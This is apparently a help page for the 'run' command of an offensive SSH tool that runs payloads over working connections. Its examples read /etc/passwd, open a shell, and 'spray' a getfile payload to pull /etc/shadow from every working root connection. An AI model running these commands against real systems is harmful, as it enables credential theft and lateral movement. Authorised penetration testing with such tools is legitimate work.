Run a payload on working connection.

# Syntax

`run [<target> <payload> [<parameters>...]]`

## Arguments

 - `<target>`: A [Connection string]([Object]-Connection), an [Endpoint]([Object]-Endpoint) or a [Host]([Object]-Host).
 - `<payload>`: A [payload]([Extensions]-payload) name.
 - `<parameters>`: Specified payload's parameters (if any).

If `<target>` and `<payload>` are provided, find a working Connection to the target and run the `<payload>` with its `<parameters>`.

Else, use the current [workspace options]([Object]-Workspace) to determine which [User]([Object]-User) and [Creds]([Object]-Creds) to connect to which [Endpoint]([Object]-Endpoint). If any of these option is not set, try every object in the workspace making a working Connection.

Any connection which hasn't been tested and flagged as working will be ignored.

# Examples

```
run SRV-WEB2 exec cat /etc/passwd
```

Find a working connection to Host `SRV-WEB2` and run payload `exec` with parameters `cat /etc/passwd`

## Workspace options

```
set connection foo:#2@192.168.1.1:22
set payload shell
run
```

Run payload `shell` on connection `foo:#2@192.168.1.1:22` if it is working.

## Spray

```
set user root
set payload getfile
set params /etc/shadow
run
```

Run payload `getfile` with parameters `/etc/shadow` on every working connection with user `root`.
